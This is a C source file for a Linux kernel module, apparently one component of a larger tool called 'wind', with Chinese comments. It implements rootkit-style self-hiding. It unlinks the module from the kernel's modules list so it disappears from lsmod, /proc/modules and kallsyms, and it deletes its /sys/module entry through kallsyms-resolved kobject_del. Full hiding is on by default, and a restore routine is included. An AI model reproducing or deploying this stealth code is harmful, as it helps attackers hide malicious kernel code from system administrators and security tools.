/*
 * modhide.c — 模块自隐藏
 *
 * 内核把所有已加载模块串成一个全局链表 modules (kernel/module/*.c 里的
 * LIST_HEAD)。/proc/modules、lsmod、以及 /proc/kallsyms 的模块符号遍历
 * 全部基于这条链表 —— 把本模块从链表里摘掉, 这三处同时就看不到了。
 *
 * /sys/module/wind 是另一个暴露面, 来自 module_kset 下每个模块的 kobject,
 * 用 kobject_del() 摘掉。
 *
 * 风险控制:
 *   - list_del 会写 THIS_MODULE->list 的 next/prev。struct module 布局在不同
 *     内核版本上会变, 偏移不一致会把相邻内存当链表节点写坏。先校验两端都是
 *     内核空间指针且不是自环, 任一不满足就放弃摘链表 (能加载 > 能隐藏)。
 *   - 摘链表后 rmmod 找不到模块 (delete_module -> find_module 走链表)。
 *     必须先 OP_MODULE_SHOW 恢复。恢复用内核自己的 modules 链表头重新
 *     list_add, 不用摘除时保存的指针 (期间可能有别的模块装卸, 旧指针失效)。
 *   - kobject_del 之后 module_param 的属性文件不会自动重建, 恢复后
 *     /sys/module/wind 目录回来了, parameters/ 不一定回来。诊断改用
 *     netlink 的 OP_STATS / OP_MODULE_STATE。
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/mutex.h>
#include <linux/version.h>
#include <generated/uapi/linux/version.h>

#include "sym.h"
#include "modhide.h"

/* 0=不隐藏 1=只摘链表 2=摘链表+摘 sysfs (默认) */
static int modhide = WIND_MODHIDE_FULL;
module_param(modhide, int, 0644);
MODULE_PARM_DESC(modhide, "0=off 1=list 2=list+sysfs (默认 2)");

typedef void (*wind_kobject_del_fn)(struct kobject *kobj);
typedef int  (*wind_kobject_add_fn)(struct kobject *kobj,
				    struct kobject *parent, const char *fmt, ...);

static wind_kobject_del_fn g_kobject_del;
static wind_kobject_add_fn g_kobject_add;

static DEFINE_MUTEX(g_modhide_lock);
static bool g_list_hidden;      /* module 链表已摘 */
static bool g_sysfs_hidden;     /* /sys/module 已摘 */
static struct kobject *g_saved_parent;
static struct kset    *g_saved_kset;

/* 只接受内核空间指针 */
static bool modhide_kptr(const void *p)
{
	unsigned long v = (unsigned long)p;

	return v >= 0xffff000000000000UL;
}

static struct list_head *modhide_modules_head(void)
{
	unsigned long a = wind_kallsyms_lookup_name("modules");

	if (!a || a == (unsigned long)-1)
		return NULL;
	return (struct list_head *)a;
}

int wind_modhide_state(void)
{
	if (g_list_hidden && g_sysfs_hidden)
		return WIND_MODHIDE_FULL;
	if (g_list_hidden)
		return WIND_MODHIDE_LIST;
	if (g_sysfs_hidden)
		return WIND_MODHIDE_LIST;   /* 只摘了 sysfs, 对外等同"隐藏了一部分" */
	return WIND_MODHIDE_OFF;
}

int wind_modhide_init(void)
{
	struct list_head *next, *prev;
	int mode = modhide;

	if (mode <= WIND_MODHIDE_OFF)
		return 0;

	mutex_lock(&g_modhide_lock);
	if (g_list_hidden || g_sysfs_hidden) {
		mutex_unlock(&g_modhide_lock);
		return 0;
	}

	/* ---- 1. 摘 sysfs ---- */
	if (mode >= WIND_MODHIDE_FULL) {
		if (!g_kobject_del)
			g_kobject_del = (wind_kobject_del_fn)
				wind_kallsyms_lookup_name("kobject_del");

		if (!g_kobject_del) {
			pr_warn("[wind-modhide] kobject_del 未解析到, 跳过 sysfs 隐藏\n");
		} else if (!THIS_MODULE->mkobj.kobj.state_in_sysfs) {
			pr_warn("[wind-modhide] 模块 kobject 不在 sysfs, 跳过\n");
		} else {
			g_saved_parent = THIS_MODULE->mkobj.kobj.parent;
			g_saved_kset   = THIS_MODULE->mkobj.kobj.kset;
			g_kobject_del(&THIS_MODULE->mkobj.kobj);
			g_sysfs_hidden = true;
			pr_info("[wind-modhide] /sys/module/%s 已摘除\n",
				THIS_MODULE->name);
		}
	}

	/* ---- 2. 摘 module 链表 ---- */
	next = THIS_MODULE->list.next;
	prev = THIS_MODULE->list.prev;

	if (!modhide_kptr(next) || !modhide_kptr(prev) ||
	    next == &THIS_MODULE->list || prev == &THIS_MODULE->list) {
		pr_warn("[wind-modhide] module 链表状态异常, 放弃摘除 "
			"(struct module 布局可能不符)\n");
		mutex_unlock(&g_modhide_lock);
		return -EINVAL;
	}

	list_del(&THIS_MODULE->list);
	g_list_hidden = true;
	mutex_unlock(&g_modhide_lock);

	pr_info("[wind-modhide] module 链表已摘除: /proc/modules / lsmod / kallsyms 均不可见\n");
	return 0;
}

int wind_modhide_restore(void)
{
	struct list_head *head;
	int ret = 0;

	mutex_lock(&g_modhide_lock);
	if (!g_list_hidden && !g_sysfs_hidden) {
		mutex_unlock(&g_modhide_lock);
		return 0;
	}

	/* ---- 1. 先挂回 module 链表 (必须最先, 否则 rmmod 找不到模块) ---- */
	if (g_list_hidden) {
		head = modhide_modules_head();
		if (!head) {
			pr_err("[wind-modhide] 恢复失败: 找不到 modules 链表头\n");
			ret = -ENOENT;
		} else {
			list_add(&THIS_MODULE->list, head);
			g_list_hidden = false;
			pr_info("[wind-modhide] module 链表已恢复\n");
		}
	}

	/* ---- 2. 重建 sysfs ---- */
	if (g_sysfs_hidden) {
		if (!g_kobject_add)
			g_kobject_add = (wind_kobject_add_fn)
				wind_kallsyms_lookup_name("kobject_add");

		if (!g_kobject_add) {
			pr_warn("[wind-modhide] kobject_add 未解析到, /sys/module 无法重建\n");
			ret = ret ? ret : -ENOENT;
		} else {
			if (g_saved_kset)
				THIS_MODULE->mkobj.kobj.kset = g_saved_kset;
			if (g_kobject_add(&THIS_MODULE->mkobj.kobj,
					  g_saved_parent, "%s",
					  THIS_MODULE->name)) {
				pr_warn("[wind-modhide] kobject_add 失败, /sys/module 未重建\n");
				ret = ret ? ret : -EIO;
			} else {
				g_sysfs_hidden = false;
				pr_info("[wind-modhide] /sys/module/%s 已重建\n",
					THIS_MODULE->name);
			}
		}
	}

	mutex_unlock(&g_modhide_lock);
	return ret;
}

void wind_modhide_exit(void)
{
	/* 由 driver_unload 主动 restore; 这里只清内部标志 */
	g_list_hidden = false;
	g_sysfs_hidden = false;
}
